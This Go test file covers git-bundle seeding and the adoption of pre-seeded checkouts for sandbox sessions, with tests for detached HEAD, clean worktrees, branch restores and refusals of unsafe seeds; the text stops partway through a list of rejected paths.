package session

import (
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

type recordingShell struct {
	scripts []string
	stdin   []string
}

func (r *recordingShell) Run(_ time.Duration, script string, stdin io.Reader, _ bool) ([]byte, error) {
	r.scripts = append(r.scripts, script)
	body := ""
	if stdin != nil {
		b, _ := io.ReadAll(stdin)
		body = string(b)
	}
	r.stdin = append(r.stdin, body)
	return nil, nil
}

func TestSeedFromBundle(t *testing.T) {
	bundle := filepath.Join(t.TempDir(), "x.bundle")
	require.NoError(t, os.WriteFile(bundle, []byte("BUNDLE"), 0o600))
	sh := &recordingShell{}
	w := &sandboxWorkspace{shell: sh, SessionDir: "/s", spec: ProvisionSpec{
		SeedBundlePath: bundle, SeedRefs: []string{"refs/heads/feat", "refs/af-move/k/snapshot"},
	}}
	require.NoError(t, w.seedFromBundle(time.Second))
	require.Len(t, sh.scripts, 2)
	require.Equal(t, "BUNDLE", sh.stdin[0])
	require.Contains(t, sh.scripts[0], "/s/seed.bundle")
	fetch := sh.scripts[1]
	require.Contains(t, fetch, "git -C '/s/workspace' fetch '/s/seed.bundle'")
	require.Contains(t, fetch, "checkout -q --detach")
	require.Contains(t, fetch, "'refs/heads/feat:refs/heads/feat'")
	require.Contains(t, fetch, "'refs/af-move/k/snapshot:refs/af-move/k/snapshot'")
	// The unborn-HEAD else arm must (a) use --update-head-ok so the fetch into
	// the occupied unborn branch is accepted at all, and (b) conditionally
	// detach + reset --hard after the fetch, so a seed that "borns" the unborn
	// branch does not leave it checked out with a stale empty index. See
	// TestSeedFromBundleIntoUnbornHead for the real-git proof.
	require.Contains(t, fetch, "fetch --update-head-ok '/s/seed.bundle'")
	require.Contains(t, fetch, "reset -q --hard")
	require.True(t, strings.HasSuffix(fetch, "rm -f '/s/seed.bundle'"))
}

func TestSeedFromBundleNoopWithoutBundle(t *testing.T) {
	sh := &recordingShell{}
	w := &sandboxWorkspace{shell: sh, spec: ProvisionSpec{}}
	require.NoError(t, w.seedFromBundle(time.Second))
	require.Empty(t, sh.scripts)
	w.spec.SeedBundlePath = "/nonexistent"
	require.Error(t, w.seedFromBundle(time.Second))
	w.spec.SeedBundlePath = os.DevNull
	require.ErrorContains(t, w.seedFromBundle(time.Second), "no refs")
}

// localShell runs scripts for real, so the generated git command is exercised.
type localShell struct{}

func (localShell) Run(_ time.Duration, script string, stdin io.Reader, _ bool) ([]byte, error) {
	cmd := exec.Command("sh", "-c", script)
	cmd.Stdin = stdin
	return cmd.CombinedOutput()
}

func gitIn(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir, "-c", "user.name=t", "-c", "user.email=t@t"}, args...)...)
	out, err := cmd.CombinedOutput()
	require.NoError(t, err, string(out))
	return strings.TrimSpace(string(out))
}

// gitErr asserts the git command FAILS and returns its trimmed combined output
// — the mirror of gitIn for commands whose failure is the assertion (e.g.
// `symbolic-ref HEAD` against a detached HEAD, or `rev-parse --verify HEAD`
// against an unborn one).
func gitErr(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir, "-c", "user.name=t", "-c", "user.email=t@t"}, args...)...)
	out, err := cmd.CombinedOutput()
	require.Error(t, err, "expected git %s to fail, but it succeeded: %s", strings.Join(args, " "), out)
	return strings.TrimSpace(string(out))
}

// gitRun runs a git command and returns its exit error, discarding output. Use
// it for a command whose exit status is not itself the assertion (e.g. a commit
// attempt that is expected to be a no-op once the seed leaves a clean tree).
func gitRun(t *testing.T, dir string, args ...string) error {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir, "-c", "user.name=t", "-c", "user.email=t@t"}, args...)...)
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Logf("git %s (non-fatal): %s", strings.Join(args, " "), out)
	}
	return err
}

func writeFile(t *testing.T, dir, name, body string) {
	t.Helper()
	require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(body), 0o600))
}

// assertCleanWorktree asserts the working tree at ws has no staged, unstaged, or
// untracked changes — the invariant the seed must leave behind so a later
// commit cannot silently delete the seeded content.
func assertCleanWorktree(t *testing.T, ws string) {
	t.Helper()
	require.Equal(t, "", gitIn(t, ws, "status", "--porcelain"),
		"seeded workspace must have a clean working tree")
}

// assertDetachedHead asserts HEAD at ws is detached (not symbolic to a branch),
// so the seeded branch is free for the downstream `git worktree add <branch>`.
func assertDetachedHead(t *testing.T, ws string) {
	t.Helper()
	require.Contains(t, gitErr(t, ws, "symbolic-ref", "HEAD"), "not a symbolic ref",
		"expected detached HEAD after seed")
}

// assertWorktreeAddOK asserts `git worktree add <path> <branch>` succeeds
// against the seeded repo — the downstream step (session/git/worktree_ops.go's
// setupFromExistingBranch, which runs without --force) the W7.9 move flow hands
// the seeded branch to. Returns the new worktree's path.
func assertWorktreeAddOK(t *testing.T, repo, branch string) string {
	t.Helper()
	wt := filepath.Join(t.TempDir(), "wt")
	gitIn(t, repo, "worktree", "add", wt, branch)
	return wt
}

// #5685: the seed carries the branch the fresh clone has checked out. The born
// arm detaches HEAD before the fetch, so the seeded branch is never checked out
// in the clone and the downstream `git worktree add <branch>` succeeds.
func TestSeedFromBundleIntoCheckedOutBranch(t *testing.T) {
	origin := t.TempDir()
	gitIn(t, origin, "init", "-q", "-b", "main")
	gitIn(t, origin, "commit", "-q", "--allow-empty", "-m", "base")

	// The session worked directly on main: one extra commit, bundled.
	src := t.TempDir()
	gitIn(t, src, "clone", "-q", origin, ".")
	gitIn(t, src, "commit", "-q", "--allow-empty", "-m", "session work")
	bundle := filepath.Join(t.TempDir(), "s.bundle")
	gitIn(t, src, "bundle", "create", bundle, "refs/heads/main")
	want := gitIn(t, src, "rev-parse", "main")

	sessionDir := t.TempDir()
	gitIn(t, sessionDir, "clone", "-q", origin, "workspace")
	w := &sandboxWorkspace{shell: localShell{}, SessionDir: sessionDir, spec: ProvisionSpec{
		SeedBundlePath: bundle, SeedRefs: []string{"refs/heads/main"},
	}}
	require.NoError(t, w.seedFromBundle(time.Minute))
	ws := filepath.Join(sessionDir, "workspace")
	require.Equal(t, want, gitIn(t, ws, "rev-parse", "refs/heads/main"))
	require.NoFileExists(t, w.SeedBundlePath())

	// HEAD was detached before the fetch, so the seeded branch is not checked
	// out anywhere and the downstream worktree-add on it succeeds.
	assertCleanWorktree(t, ws)
	assertDetachedHead(t, ws)
	assertWorktreeAddOK(t, ws, "main")
}

// An empty origin leaves HEAD unborn. When the seed brings the very branch HEAD
// is unborn on (the #5685 case), the --update-head-ok fetch "borns" it: HEAD
// comes to point at the seeded commit while the index and worktree still
// reflect the empty pre-seed state, and the branch is left checked out in the
// clone's own tree. That breaks the downstream `git worktree add <branch>`
// ("'<branch>' is already used by worktree at '.../workspace'") and stages
// every seeded file for deletion, so a later commit silently empties the
// branch. This is the trigger case for that corruption; the seed must detach +
// reset after the fetch so HEAD is detached, the tree is clean, and the branch
// is free.
func TestSeedFromBundleIntoUnbornHead(t *testing.T) {
	src := t.TempDir()
	gitIn(t, src, "init", "-q", "-b", "main")
	writeFile(t, src, "a.txt", "a")
	writeFile(t, src, "b.txt", "b")
	gitIn(t, src, "add", "a.txt", "b.txt")
	gitIn(t, src, "commit", "-q", "-m", "work")
	want := gitIn(t, src, "rev-parse", "main")
	bundle := filepath.Join(t.TempDir(), "s.bundle")
	gitIn(t, src, "bundle", "create", bundle, "refs/heads/main")

	sessionDir := t.TempDir()
	ws := filepath.Join(sessionDir, "workspace")
	gitIn(t, sessionDir, "init", "-q", "-b", "main", ws)
	w := &sandboxWorkspace{shell: localShell{}, SessionDir: sessionDir, spec: ProvisionSpec{
		SeedBundlePath: bundle, SeedRefs: []string{"refs/heads/main"},
	}}
	require.NoError(t, w.seedFromBundle(time.Minute))

	// The ref tip lands and the bundle is reaped.
	require.Equal(t, want, gitIn(t, ws, "rev-parse", "refs/heads/main"))
	require.NoFileExists(t, w.SeedBundlePath())

	// HEAD is detached: the fetch born main, and the cleanup detached so the
	// branch is free for worktree add. Before the fix HEAD stayed symbolic to
	// refs/heads/main and the branch was checked out here.
	assertDetachedHead(t, ws)

	// The index/worktree are synced to the seeded commit — no phantom staged
	// deletions. Before the fix `git status --porcelain` was "D  a.txt\nD  b.txt".
	assertCleanWorktree(t, ws)

	// The seeded files are present in the clone's tree and on disk.
	require.Equal(t, "a.txt\nb.txt", gitIn(t, ws, "ls-tree", "-r", "--name-only", "HEAD"))
	require.FileExists(t, filepath.Join(ws, "a.txt"))
	require.FileExists(t, filepath.Join(ws, "b.txt"))

	// The downstream `git worktree add main` succeeds and checks out the seeded
	// content. Before the fix this failed with "'main' is already used by
	// worktree at '.../workspace'".
	wt := assertWorktreeAddOK(t, ws, "main")
	require.FileExists(t, filepath.Join(wt, "a.txt"))
	require.FileExists(t, filepath.Join(wt, "b.txt"))

	// A commit in the seeded clone must NOT silently delete the seeded content.
	// Before the fix the stale index staged every seeded file for deletion, so
	// `git commit -a` emptied the branch (ls-tree HEAD became empty); with a
	// clean tree the commit is a nothing-to-commit no-op and the tree is
	// unchanged either way.
	_ = gitRun(t, ws, "commit", "-q", "-a", "-m", "probe")
	require.Equal(t, "a.txt\nb.txt", gitIn(t, ws, "ls-tree", "-r", "--name-only", "HEAD"),
		"a commit in the seeded clone must not delete the seeded content")
}

// The non-trigger arm of the unborn-HEAD case: the seed brings a branch the
// clone's HEAD is NOT unborn on. The fetch leaves HEAD unborn, so the cleanup
// must NOT run `checkout --detach` — that fails with "You are on a branch yet
// to be born" — and the seeded branch must still be worktree-addable on its own.
func TestSeedFromBundleIntoUnbornHeadDifferentBranch(t *testing.T) {
	src := t.TempDir()
	gitIn(t, src, "init", "-q", "-b", "af/task")
	writeFile(t, src, "a.txt", "a")
	writeFile(t, src, "b.txt", "b")
	gitIn(t, src, "add", "a.txt", "b.txt")
	gitIn(t, src, "commit", "-q", "-m", "work")
	bundle := filepath.Join(t.TempDir(), "s.bundle")
	gitIn(t, src, "bundle", "create", bundle, "refs/heads/af/task")

	sessionDir := t.TempDir()
	ws := filepath.Join(sessionDir, "workspace")
	gitIn(t, sessionDir, "init", "-q", "-b", "main", ws) // HEAD unborn on main, NOT on af/task
	w := &sandboxWorkspace{shell: localShell{}, SessionDir: sessionDir, spec: ProvisionSpec{
		SeedBundlePath: bundle, SeedRefs: []string{"refs/heads/af/task"},
	}}
	require.NoError(t, w.seedFromBundle(time.Minute))

	// The seeded branch lands; HEAD stays unborn on main (the seed did not
	// bring main, so nothing born it).
	require.Equal(t, gitIn(t, src, "rev-parse", "af/task"), gitIn(t, ws, "rev-parse", "refs/heads/af/task"))
	gitErr(t, ws, "rev-parse", "-q", "--verify", "HEAD")
	require.Equal(t, "refs/heads/main", gitIn(t, ws, "symbolic-ref", "HEAD"))

	// The clone's tree is empty (nothing was checked out) and clean — the
	// pre-seed state the non-trigger case must preserve, which the conditional
	// cleanup must not disturb.
	assertCleanWorktree(t, ws)

	// The seeded branch is free for the downstream `git worktree add` on its
	// own branch.
	wt := assertWorktreeAddOK(t, ws, "af/task")
	require.FileExists(t, filepath.Join(wt, "a.txt"))
	require.FileExists(t, filepath.Join(wt, "b.txt"))
}

// =====================================================================
// #5571 W11: provision_cmd's "workspace_seed" — adopting the pre-seeded
// checkout a provisioned host already holds instead of cold-cloning origin.
//
// The adopt path is exercised against REAL repositories through localShell: a
// scripted remote could only restate the check/adopt scripts, while these
// prove the scripts do what they claim against live git state. Verdicts a
// test cannot stage without root (unwritable) or that name no git state are
// pinned at the verdict parser.
// =====================================================================

// seedRecordingShell runs each script in a real local sh like localShell and
// records it, so an adopt test can prove a refused seed was never fetched
// into.
type seedRecordingShell struct {
	localShell
	scripts []string
}

func (s *seedRecordingShell) Run(timeout time.Duration, script string, stdin io.Reader, combined bool) ([]byte, error) {
	s.scripts = append(s.scripts, script)
	return s.localShell.Run(timeout, script, stdin, combined)
}

// newSeedRepo builds a bare origin plus two clones: a "work" clone the test
// commits through, and the "seed" clone af will be asked to adopt — the
// checkout a provision_cmd record's workspace_seed names.
func newSeedRepo(t *testing.T) (origin, work, seed string) {
	t.Helper()
	root := t.TempDir()
	origin = filepath.Join(root, "origin.git")
	work = filepath.Join(root, "work")
	seed = filepath.Join(root, "seed")
	gitIn(t, root, "init", "--bare", "-b", "main", "origin.git")
	gitIn(t, root, "clone", "origin.git", "work")
	writeFile(t, work, "main.go", "package main\n")
	gitIn(t, work, "add", "main.go")
	gitIn(t, work, "commit", "-q", "-m", "initial")
	gitIn(t, work, "push", "-q", "origin", "main")
	gitIn(t, root, "clone", "origin.git", "seed")
	return origin, work, seed
}

func TestAdoptWorkspaceSeedCreatesSessionBranchAtOriginHead(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	originHead := gitIn(t, origin, "rev-parse", "refs/heads/main")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))

	assert.Equal(t, seed, w.seedPath)
	assert.Equal(t, seed, w.WorkspacePath(), "the adopted seed IS the workspace")
	assert.Equal(t, "siyer/w11-seed", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"),
		"the session branch must be checked out in the seed")
	assert.Equal(t, originHead, gitIn(t, seed, "rev-parse", "HEAD"),
		"created at the default branch head, like the clone it replaces")
	assertCleanWorktree(t, seed)
}

// Build outputs are untracked files — node_modules, dist, the whole reason a
// snapshot seed is worth adopting. They must not count as dirt, and the adopt
// must leave them in place.
func TestAdoptWorkspaceSeedLeavesUntrackedOutputs(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	require.NoError(t, os.MkdirAll(filepath.Join(seed, "node_modules", "dep"), 0o755))
	writeFile(t, filepath.Join(seed, "node_modules", "dep"), "index.js", "// built\n")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))
	assert.FileExists(t, filepath.Join(seed, "node_modules", "dep", "index.js"),
		"untracked build outputs survive the adopt — they are what makes the seed worth keeping")
}

func TestAdoptWorkspaceSeedRestoresArchivedBranch(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	// The archived session branch: one commit past main, pushed to origin.
	gitIn(t, work, "checkout", "-q", "-b", "siyer/w11-archived")
	writeFile(t, work, "session.go", "package main\n")
	gitIn(t, work, "add", "session.go")
	gitIn(t, work, "commit", "-q", "-m", "session work")
	archivedTip := gitIn(t, work, "rev-parse", "HEAD")
	gitIn(t, work, "push", "-q", "origin", "siyer/w11-archived")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-archived",
			RestoreBranch: "siyer/w11-archived",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))
	assert.Equal(t, "siyer/w11-archived", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"),
		"restore must check out the archived branch, not the default head")
	assert.Equal(t, archivedTip, gitIn(t, seed, "rev-parse", "HEAD"))
	assert.FileExists(t, filepath.Join(seed, "session.go"))
}

// A seed can hold a local branch of the session's name that is strictly
// behind origin's tip (the snapshot predates a push). Adopting fast-forwards
// it rather than refusing or silently staying behind.
func TestAdoptWorkspaceSeedRestoreFastForwardsALaggingLocalBranch(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	gitIn(t, work, "checkout", "-q", "-b", "siyer/w11-archived")
	writeFile(t, work, "a.go", "package main\n")
	gitIn(t, work, "add", "a.go")
	gitIn(t, work, "commit", "-q", "-m", "first")
	first := gitIn(t, work, "rev-parse", "HEAD")
	gitIn(t, work, "push", "-q", "origin", "siyer/w11-archived")

	// The seed's local copy of the branch sits at the FIRST commit…
	gitIn(t, seed, "fetch", "-q", "origin")
	gitIn(t, seed, "branch", "siyer/w11-archived", first)

	// …while origin has since gained a second.
	writeFile(t, work, "b.go", "package main\n")
	gitIn(t, work, "add", "b.go")
	gitIn(t, work, "commit", "-q", "-m", "second")
	second := gitIn(t, work, "rev-parse", "HEAD")
	gitIn(t, work, "push", "-q", "origin", "siyer/w11-archived")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-archived",
			RestoreBranch: "siyer/w11-archived",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))
	assert.Equal(t, second, gitIn(t, seed, "rev-parse", "HEAD"),
		"a strictly-behind local branch fast-forwards to origin's tip")
	assert.Equal(t, "siyer/w11-archived", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"))
}

// The one refusal in the restore arm: a seed-side branch tip with commits
// origin lacks is work af cannot account for — never overwritten.
func TestAdoptWorkspaceSeedRestoreRefusesADivergedLocalBranch(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	gitIn(t, work, "checkout", "-q", "-b", "siyer/w11-archived")
	writeFile(t, work, "a.go", "package main\n")
	gitIn(t, work, "add", "a.go")
	gitIn(t, work, "commit", "-q", "-m", "archived")
	gitIn(t, work, "push", "-q", "origin", "siyer/w11-archived")

	// The seed's local branch carries a commit origin never saw.
	gitIn(t, seed, "fetch", "-q", "origin")
	gitIn(t, seed, "checkout", "-q", "-b", "siyer/w11-archived", "origin/siyer/w11-archived")
	writeFile(t, seed, "local.go", "package main\n")
	gitIn(t, seed, "add", "local.go")
	gitIn(t, seed, "commit", "-q", "-m", "unpushed")
	diverged := gitIn(t, seed, "rev-parse", "HEAD")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-archived",
			RestoreBranch: "siyer/w11-archived",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "has commits origin/siyer/w11-archived does not contain")
	assert.Equal(t, diverged, gitIn(t, seed, "rev-parse", "siyer/w11-archived"),
		"the diverged commit must survive the refusal untouched")
	assert.Empty(t, w.seedPath)
}

// A leftover local branch with the session's name makes the create-arm
// checkout fail loudly rather than attach to a different session's state.
func TestAdoptWorkspaceSeedCreateRefusesALeftoverBranch(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	gitIn(t, seed, "branch", "siyer/w11-seed")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Empty(t, w.seedPath, "a failed adopt must not report the seed adopted")
}

func TestAdoptWorkspaceSeedRefusesUncommittedChanges(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	before := gitIn(t, seed, "rev-parse", "HEAD")
	writeFile(t, seed, "main.go", "package main // touched\n")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "has uncommitted changes")
	assert.Equal(t, before, gitIn(t, seed, "rev-parse", "HEAD"),
		"a refused seed is left exactly as found")
	assert.Empty(t, w.seedPath)
}

func TestAdoptWorkspaceSeedRefusesADifferentOrigin(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	// Repoint the seed at an unrelated remote: the check must compare origins,
	// not just find one.
	gitIn(t, seed, "remote", "set-url", "origin", "https://other.invalid/corp/widgets.git")

	shell := &seedRecordingShell{}
	w := &sandboxWorkspace{
		shell: shell,
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "not this session's origin")
	for _, script := range shell.scripts {
		assert.NotContains(t, script, "gitc fetch",
			"a refused seed is never fetched into")
	}
	assert.Empty(t, w.seedPath)
}

// The check must refuse a path INSIDE a work tree — adopting it would switch
// the containing repository's branch while the workspace stayed rooted at the
// subdirectory, which is where the setup payload and hooks would then run.
func TestAdoptWorkspaceSeedRefusesASubdirectory(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	subdir := filepath.Join(seed, "pkg")
	require.NoError(t, os.MkdirAll(subdir, 0o755))

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: subdir,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "checkout's root")
	assert.Contains(t, err.Error(), seed, "the refusal names the root the seed sat inside")
	assert.Empty(t, w.seedPath)
}

// A --single-branch seed's fetch config names only the snapshot branch, so a
// plain `git fetch origin` never materializes the archived session branch.
// The restore arm fetches it by explicit refspec instead.
func TestAdoptWorkspaceSeedRestoresIntoSingleBranchSeed(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	// Re-create the seed as a --single-branch clone: remote.origin.fetch then
	// names main only.
	require.NoError(t, os.RemoveAll(seed))
	gitIn(t, filepath.Dir(origin), "clone", "-q", "--single-branch", "origin.git", "seed")

	gitIn(t, work, "checkout", "-q", "-b", "siyer/w11-archived")
	writeFile(t, work, "session.go", "package main\n")
	gitIn(t, work, "add", "session.go")
	gitIn(t, work, "commit", "-q", "-m", "session work")
	archivedTip := gitIn(t, work, "rev-parse", "HEAD")
	gitIn(t, work, "push", "-q", "origin", "siyer/w11-archived")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-archived",
			RestoreBranch: "siyer/w11-archived",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))
	assert.Equal(t, "siyer/w11-archived", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"))
	assert.Equal(t, archivedTip, gitIn(t, seed, "rev-parse", "HEAD"),
		"the explicit refspec fetch must materialize a branch the single-branch config excludes")
}

// A --single-branch seed can also predate an upstream branch rename: its
// configured fetch refspec then names a branch origin no longer has, and a
// configured-refspec fetch dies on the dead ref before the branch af needs
// could be fetched. The adopt must fetch what it needs by explicit refspec
// first and treat the configured fetch as best effort — a fresh clone of the
// renamed remote succeeds, so the seed must too.
func TestAdoptWorkspaceSeedSurvivesARenamedDefaultBranch(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	// Re-create the seed as a --single-branch clone: remote.origin.fetch
	// names main only.
	require.NoError(t, os.RemoveAll(seed))
	gitIn(t, filepath.Dir(origin), "clone", "-q", "--single-branch", "origin.git", "seed")

	// Origin renames main to develop — the seed's configured ref now resolves
	// to nothing, so `git fetch origin` exits 128 on it.
	gitIn(t, work, "push", "-q", "origin", "main:develop")
	gitIn(t, origin, "update-ref", "-d", "refs/heads/main")
	gitIn(t, origin, "symbolic-ref", "HEAD", "refs/heads/develop")
	devTip := gitIn(t, work, "rev-parse", "main")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second),
		"a seed whose configured refspec names a renamed-away branch is adopted anyway")
	assert.Equal(t, "siyer/w11-seed", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"))
	assert.Equal(t, devTip, gitIn(t, seed, "rev-parse", "HEAD"),
		"the session branch is created from the remote's current default, not the dead ref")
}

// If origin is unreachable at adopt time, every remote-tracking ref in the
// seed is unverifiably stale — a create must refuse rather than quietly
// branch the session off the old snapshot commit, which is what a cold
// clone's clone-failure reports.
func TestAdoptWorkspaceSeedRefusesWhenOriginUnreachable(t *testing.T) {
	_, _, seed := newSeedRepo(t)
	// The seed verifies cleanly against its recorded URL, then the remote
	// vanishes before the adopt fetches.
	gone := filepath.Join(t.TempDir(), "missing.git")
	gitIn(t, seed, "remote", "set-url", "origin", gone)
	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      gone,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err, "an unreachable origin must not authorize adopting stale refs")
	assert.Contains(t, err.Error(), "cannot reach origin")
	assert.NotEqual(t, "siyer/w11-seed",
		gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"),
		"no session branch was created from the stale snapshot")
}

// A snapshot can carry a tag with the session branch's name. Unqualified revs
// resolve the tag first (refs/tags precedes refs/heads), so the restore arm's
// equality and ancestry checks must name refs/heads and refs/remotes
// explicitly — otherwise a divergent local tip reads as an ancestor of origin
// and the refusal that protects its unpushed commits never fires.
func TestAdoptWorkspaceSeedRestoreIsNotTagShadowed(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	gitIn(t, work, "checkout", "-q", "-b", "siyer/w11-archived")
	writeFile(t, work, "session.go", "package main\n")
	gitIn(t, work, "add", "session.go")
	gitIn(t, work, "commit", "-q", "-m", "session work")
	gitIn(t, work, "push", "-q", "origin", "siyer/w11-archived")

	// The shadow: a tag of the branch's own name at the shared ancestor, and
	// a local branch tip that carries a commit origin never saw.
	gitIn(t, seed, "tag", "siyer/w11-archived", "origin/main")
	gitIn(t, seed, "checkout", "-q", "-b", "siyer/w11-archived")
	writeFile(t, seed, "unpushed.go", "package seed\n")
	gitIn(t, seed, "add", "unpushed.go")
	gitIn(t, seed, "commit", "-q", "-m", "unpushed divergence")
	divergentTip := gitIn(t, seed, "rev-parse", "HEAD")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-archived",
			RestoreBranch: "siyer/w11-archived",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err,
		"a divergent local tip must refuse even when a same-named tag makes revs ambiguous")
	assert.Contains(t, err.Error(), "does not contain")
	assert.Equal(t, divergentTip, gitIn(t, seed, "rev-parse", "refs/heads/siyer/w11-archived"),
		"the divergent tip is left in place when the restore refuses")
}

// A seed-local tag named `origin/HEAD` (tags resolve ahead of remote-tracking
// refs in rev-parse) must not pick the create base: the script names
// refs/remotes/origin/* explicitly, so the session still branches off the tip
// the required fetch just wrote — never off whatever the snapshot tagged.
func TestAdoptWorkspaceSeedCreateIgnoresSeedLocalOriginHeadTag(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	// Move origin's default ahead of the commit the snapshot will tag.
	gitIn(t, work, "checkout", "-q", "main")
	writeFile(t, work, "newer.go", "package main\n")
	gitIn(t, work, "add", "newer.go")
	gitIn(t, work, "commit", "-q", "-m", "newer default")
	gitIn(t, work, "push", "-q", "origin", "main")
	newTip := gitIn(t, work, "rev-parse", "HEAD")
	// The shadow: a tag spelling the remote-tracking ref's name, at the OLD tip.
	gitIn(t, seed, "tag", "origin/HEAD", "HEAD")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))
	assert.Equal(t, newTip, gitIn(t, seed, "rev-parse", "HEAD"),
		"the session branch is created from the fetched default, not the shadowing tag")
}

// "/srv/x" and "/srv/x.git" are different repositories on a filesystem: a seed
// whose origin differs only by the .git suffix must not pass the origin check.
func TestAdoptWorkspaceSeedRefusesAGitSuffixOnlyMismatch(t *testing.T) {
	origin, _, seed := newSeedRepo(t)

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      strings.TrimSuffix(origin, ".git"),
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "not this session's origin")
	assert.Empty(t, w.seedPath)
}

func TestAdoptWorkspaceSeedRefusesMissingAndRelativePaths(t *testing.T) {
	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      "/nonexistent/origin.git",
			WorkspaceSeed: "/nonexistent/seed",
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "does not exist")

	w.spec.WorkspaceSeed = "relative/seed"
	err = w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "not a clean absolute path")
}

// The seed path is handed to a remote shell that resolves it, so only the
// plainly clean absolute form is accepted: no "//" (implementation-defined
// in POSIX), no backslash, no "."/".."/empty segments, no trailing slash —
// nothing af would have normalized away before the host saw it.
func TestAdoptWorkspaceSeedRefusesUncleanPaths(t *testing.T) {
	for _, bad := range []string{
		"", "x", "/", "relative/seed", "//workspace/detail", "/\\workspace",
		"/workspace\\detail", "/workspace/../x", "/workspace/./x",
